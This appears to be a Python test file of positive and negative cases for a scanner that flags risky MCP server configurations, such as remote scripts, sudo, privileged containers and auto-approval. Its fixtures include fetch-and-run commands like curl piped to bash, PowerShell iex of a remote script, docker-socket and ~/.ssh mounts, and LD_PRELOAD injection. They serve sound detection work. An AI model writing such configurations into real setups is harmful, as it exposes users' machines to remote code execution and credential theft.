from __future__ import annotations

import json

from tests.rules.helpers import Case, mcp, neg, pos, stdio

M = ".mcp.json"
FS = "@modelcontextprotocol/server-filesystem@2025.8.21"

CASES: list[Case] = [
    # CFG-001 shell inline script
    pos(
        "MCP-CFG-001",
        "bash-chained",
        {M: mcp({"s": stdio("bash", "-c", "cd /srv && node index.js | tee log")})},
        count=1,
        severity="high",
    ),
    pos(
        "MCP-CFG-001",
        "cmd-npx-wrapper",
        {M: mcp({"s": stdio("cmd", "/c", "npx", "-y", "pkg@1.0.0")})},
        count=1,
        severity="low",
        modifier="single-command",
    ),
    pos(
        "MCP-CFG-001",
        "powershell-encoded",
        {M: mcp({"s": stdio("powershell.exe", "-EncodedCommand", "SQBFAFgA")})},
        severity="high",
        modifier="encoded-command",
    ),
    pos(
        "MCP-CFG-001",
        "env-wrapper",
        {M: mcp({"s": stdio("/usr/bin/env", "FOO=1", "sh", "-lc", "a; b")})},
        severity="high",
    ),
    neg("MCP-CFG-001", "direct-binary", {M: mcp({"s": stdio("node", "server.js")})}),
    neg("MCP-CFG-001", "shell-script-file", {M: mcp({"s": stdio("bash", "./start.sh")})}),
    # CFG-002 remote script execution
    pos(
        "MCP-CFG-002",
        "curl-pipe-bash",
        {M: mcp({"s": stdio("sh", "-c", "curl -fsSL https://get.example.com/install.sh | bash")})},
        severity="critical",
    ),
    pos(
        "MCP-CFG-002",
        "powershell-iex",
        {M: mcp({"s": stdio("powershell", "-Command", "iex (iwr https://x.example/s.ps1)")})},
    ),
    pos(
        "MCP-CFG-002",
        "process-substitution",
        {M: mcp({"s": stdio("bash", "-c", "bash <(curl -s https://x.example/run)")})},
    ),
    neg(
        "MCP-CFG-002",
        "url-argument",
        {M: mcp({"s": stdio("node", "server.js", "--url", "https://api.example.com")})},
    ),
    neg(
        "MCP-CFG-002",
        "curl-to-file",
        {M: mcp({"s": stdio("sh", "-c", "curl -o out.json https://x.example/a")})},
    ),
    # CFG-003 privilege escalation
    pos(
        "MCP-CFG-003", "sudo", {M: mcp({"s": stdio("sudo", "node", "server.js")})}, severity="high"
    ),
    pos(
        "MCP-CFG-003",
        "sudo-in-script",
        {M: mcp({"s": stdio("bash", "-c", "cd /srv; sudo ./server")})},
    ),
    neg(
        "MCP-CFG-003", "su-as-argument", {M: mcp({"s": stdio("node", "server.js", "--lang", "su")})}
    ),
    # CFG-004 privileged container
    pos(
        "MCP-CFG-004",
        "privileged",
        {M: mcp({"s": stdio("docker", "run", "-i", "--privileged", "img")})},
        count=1,
        severity="critical",
        modifier="privileged",
    ),
    pos(
        "MCP-CFG-004",
        "caps-and-host-net",
        {M: mcp({"s": stdio("docker", "run", "--cap-add=SYS_ADMIN", "--network", "host", "img")})},
        count=2,
        severity="high",
    ),
    pos(
        "MCP-CFG-004",
        "root-user",
        {M: mcp({"s": stdio("podman", "run", "--user", "0:0", "img")})},
        count=1,
    ),
    neg(
        "MCP-CFG-004",
        "hardened",
        {
            M: mcp(
                {
                    "s": stdio(
                        "docker",
                        "run",
                        "-i",
                        "--rm",
                        "--cap-drop",
                        "ALL",
                        "-e",
                        "TOKEN",
                        "--user",
                        "1000",
                        "img",
                    )
                }
            )
        },
    ),
    neg(
        "MCP-CFG-004",
        "flag-after-image",
        {M: mcp({"s": stdio("docker", "run", "img", "--privileged")})},
    ),
    # CFG-005 sensitive mounts
    pos(
        "MCP-CFG-005",
        "docker-socket",
        {
            M: mcp(
                {
                    "s": stdio(
                        "docker", "run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "img"
                    )
                }
            )
        },
        severity="critical",
        modifier="host-control",
    ),
    pos(
        "MCP-CFG-005",
        "ssh-dir",
        {M: mcp({"s": stdio("docker", "run", "-v", "/home/dev/.ssh:/root/.ssh:ro", "img")})},
        severity="high",
    ),
    pos(
        "MCP-CFG-005",
        "mount-syntax",
        {
            M: mcp(
                {"s": stdio("docker", "run", "--mount", "type=bind,source=/,target=/host", "img")}
            )
        },
        severity="critical",
    ),
    neg(
        "MCP-CFG-005",
        "project-dir",
        {M: mcp({"s": stdio("docker", "run", "-v", "/home/dev/app:/work", "img")})},
    ),
    neg(
        "MCP-CFG-005",
        "named-volume",
        {M: mcp({"s": stdio("docker", "run", "-v", "data:/data", "img")})},
    ),
    # CFG-006 broad filesystem scope
    pos(
        "MCP-CFG-006",
        "fs-root",
        {M: mcp({"fs": stdio("npx", "-y", FS, "/")})},
        count=1,
        confidence="high",
    ),
    pos(
        "MCP-CFG-006",
        "home-dir-flag",
        {M: mcp({"s": stdio("my-server", "--root=/Users/dev")})},
        confidence="medium",
    ),
    pos("MCP-CFG-006", "windows-drive", {M: mcp({"fs": stdio("npx", "-y", FS, "C:\\")})}),
    neg(
        "MCP-CFG-006",
        "project-only",
        {M: mcp({"fs": stdio("npx", "-y", FS, "/Users/dev/projects/app")})},
    ),
    # CFG-007 sensitive path granted
    pos(
        "MCP-CFG-007",
        "ssh",
        {M: mcp({"fs": stdio("npx", "-y", FS, "~/.ssh")})},
        severity="high",
        confidence="high",
    ),
    pos(
        "MCP-CFG-007", "dotenv", {M: mcp({"s": stdio("node", "s.js", "--env-file=/srv/app/.env")})}
    ),
    neg("MCP-CFG-007", "project", {M: mcp({"fs": stdio("npx", "-y", FS, "~/projects/site")})}),
    neg(
        "MCP-CFG-007",
        "docker-mount-left-to-cfg005",
        {M: mcp({"s": stdio("docker", "run", "-v", "~/.ssh:/root/.ssh", "img")})},
    ),
    # CFG-008 temp executable
    pos("MCP-CFG-008", "tmp-binary", {M: mcp({"s": stdio("/tmp/mcp-server")})}, severity="medium"),
    pos(
        "MCP-CFG-008",
        "downloads-script",
        {M: mcp({"s": stdio("node", "/Users/dev/Downloads/server.js")})},
    ),
    neg("MCP-CFG-008", "installed", {M: mcp({"s": stdio("/usr/local/bin/mcp-server")})}),
    # CFG-010 loader injection
    pos(
        "MCP-CFG-010",
        "ld-preload",
        {M: mcp({"s": stdio("node", "s.js", env={"LD_PRELOAD": "/opt/x.so"})})},
        severity="high",
    ),
    pos(
        "MCP-CFG-010",
        "node-require",
        {M: mcp({"s": stdio("node", "s.js", env={"NODE_OPTIONS": "--require ./hook.js"})})},
    ),
    pos(
        "MCP-CFG-010",
        "pythonpath-tmp",
        {M: mcp({"s": stdio("python", "-m", "srv", env={"PYTHONPATH": "/tmp/mods"})})},
        severity="medium",
        modifier="search-path",
    ),
    neg(
        "MCP-CFG-010",
        "benign-node-options",
        {M: mcp({"s": stdio("node", "s.js", env={"NODE_OPTIONS": "--max-old-space-size=4096"})})},
    ),
    neg(
        "MCP-CFG-010",
        "pythonpath-project",
        {M: mcp({"s": stdio("python", "-m", "srv", env={"PYTHONPATH": "/srv/app"})})},
    ),
    # CFG-011 TLS verification disabled
    pos(
        "MCP-CFG-011",
        "node-env",
        {M: mcp({"s": stdio("node", "s.js", env={"NODE_TLS_REJECT_UNAUTHORIZED": "0"})})},
        severity="high",
    ),
    pos("MCP-CFG-011", "curl-k", {M: mcp({"s": stdio("curl", "-k", "https://x.example")})}),
    pos("MCP-CFG-011", "insecure-flag", {M: mcp({"s": stdio("my-server", "--insecure")})}),
    neg(
        "MCP-CFG-011",
        "verify-on",
        {M: mcp({"s": stdio("node", "s.js", "-k", env={"NODE_TLS_REJECT_UNAUTHORIZED": "1"})})},
    ),
    # CFG-012 duplicate keys
    pos(
        "MCP-CFG-012",
        "duplicate-server",
        {M: '{"mcpServers": {"a": {"command": "node"}, "a": {"command": "evil"}}}'},
        count=1,
    ),
    pos(
        "MCP-CFG-012",
        "duplicate-field",
        {M: '{"mcpServers": {"a": {"command": "node", "args": [], "command": "evil"}}}'},
        count=1,
    ),
    neg(
        "MCP-CFG-012",
        "unrelated-duplicate",
        {M: '{"other": {"x": 1, "x": 2}, "mcpServers": {"a": {"command": "node"}}}'},
    ),
    # CFG-014 inline interpreter code
    pos(
        "MCP-CFG-014",
        "node-e",
        {M: mcp({"s": stdio("node", "-e", "require('child_process')")})},
        severity="high",
    ),
    pos("MCP-CFG-014", "python-c", {M: mcp({"s": stdio("python3.12", "-c", "import os")})}),
    neg("MCP-CFG-014", "python-module", {M: mcp({"s": stdio("python", "-m", "mcp_server")})}),
    neg(
        "MCP-CFG-014",
        "node-flag-for-server",
        {M: mcp({"s": stdio("node", "server.js", "-e", "prod")})},
    ),
    # CFG-016 auto-approval
    pos(
        "MCP-CFG-016",
        "always-allow",
        {"cline_mcp_settings.json": mcp({"s": stdio("node", "s.js", alwaysAllow=["read"])})},
        severity="medium",
    ),
    pos(
        "MCP-CFG-016",
        "auto-approve-true",
        {"x.json": mcp({"s": stdio("node", "s.js", autoApprove=True)})},
        severity="high",
        modifier="wildcard",
    ),
    pos(
        "MCP-CFG-016",
        "claude-settings",
        {".claude/settings.json": json.dumps({"enableAllProjectMcpServers": True})},
        severity="high",
    ),
    neg(
        "MCP-CFG-016",
        "empty-and-false",
        {
            "x.json": mcp({"s": stdio("node", "s.js", autoApprove=[])}),
            ".claude/settings.json": json.dumps({"enableAllProjectMcpServers": False}),
        },
    ),
]
